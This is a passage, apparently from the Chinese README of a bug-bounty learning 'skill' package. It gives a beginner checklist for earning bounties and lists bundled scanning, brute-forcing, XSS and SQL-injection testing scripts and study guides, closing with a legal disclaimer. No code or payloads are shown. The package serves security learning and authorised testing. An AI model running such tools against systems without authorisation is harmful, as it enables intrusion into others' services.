- [ ] 注册腾讯TSRC账号
- [ ] 阅读TSRC《漏洞提交规范》
- [ ] 搭建DVWA靶场练手
- [ ] 学会用Burp Suite抓包改包
- [ ] 挖到第一个越权/信息泄露漏洞
- [ ] 写报告提交，拿到第一笔奖金
- [ ] 加入SRC掘金交流群（QQ/微信）
- [ ] 每月设定掘金目标（如：月入3000元）

---

## 资源文件说明

本技能包含以下文件，共 **6 个脚本工具 + 1 个字典文件 + 15 个学习文档 + 1 个图标**：

### 脚本工具

| 文件路径 | 功能 | 掘金相关度 |
|----------|------|------------|
| `scripts/check_env.py` | 环境自检脚本（运行前先检测） | ⭐⭐⭐⭐ |
| `scripts/port_scanner.py` | TCP端口扫描器 | 辅助工具 |
| `scripts/dir_bruteforce.py` | Web目录/文件爆破 | 辅助工具 |
| `scripts/wordlist.txt` | 目录爆破字典（100+常见路径） | 配套文件 |
| `scripts/subdomain_enum.py` | 子域名枚举器（多线程+超时控制） | ⭐⭐⭐ |
| `scripts/xss_scanner.py` | 反射型XSS漏洞扫描器 | ⭐⭐⭐ |
| `scripts/sql_injection_tester.py` | SQL注入检测器（GET/POST支持） | ⭐⭐⭐⭐ |

### 学习文档

| 文件路径 | 内容 | 掘金相关度 |
|----------|------|------------|
| `README.md` | 快速入门指南 | ⭐⭐⭐（必看） |
| `requirements.txt` | Python依赖清单 | ⭐⭐（安装依赖） |
| `references/01_legal_basics.md` | 法律基础与合规边界 | ⭐⭐（必须看） |
| `references/02_computer_basics.md` | 计算机基础 | ⭐⭐（打基础） |
| `references/03_python_practice.md` | Python编程实战 | ⭐⭐⭐（写自动化脚本） |
| `references/04_kali_linux.md` | Kali Linux工具 | ⭐⭐⭐（信息收集） |
| `references/05_metasploit.md` | Metasploit框架 | ⭐⭐⭐（漏洞利用） |
| `references/06_web_security_top10.md` | Web安全Top10详解 | ⭐⭐⭐⭐⭐（掘金核心） |
| `references/07_penetration_test.md` | 渗透测试 | ⭐⭐⭐⭐（完整流程） |
| `references/08_range_practice.md` | 靶场练手 | ⭐⭐⭐（动手实践） |
| `references/09_huwang_defense.md` | 护网攻防 | ⭐⭐⭐（应急响应） |
| `references/10_ctf_competition.md` | CTF竞赛 | ⭐⭐（比赛备赛） |
| `references/11_src_mining.md` | SRC漏洞挖掘实战 | ⭐⭐⭐⭐⭐（掘金实战） |
| `references/12_internal_network.md` | 内网渗透 | ⭐⭐⭐⭐（进阶） |
| `references/13_enterprise_security.md` | 企业安全 | ⭐⭐⭐（等保/代码审计） |
| `references/14_cloud_security.md` | 云安全 | ⭐⭐⭐（进阶方向） |
| `references/15_interview_employment.md` | 面试就业 | ⭐⭐⭐（求职） |

### 其他文件

| 文件路径 | 说明 |
|----------|------|
| `assets/icon.png` | 技能图标（128x128） |

---

**免责声明**：本技能仅用于合法授权的安全测试与学习研究，严禁用于非法用途。学习者需遵守《网络安全法》及相关法律法规，在合法范围内进行技术学习与实践。

**掘金宣言**：用技术创造价值，用合法手段赚钱。每一个提交的漏洞，都在让互联网更安全！💪
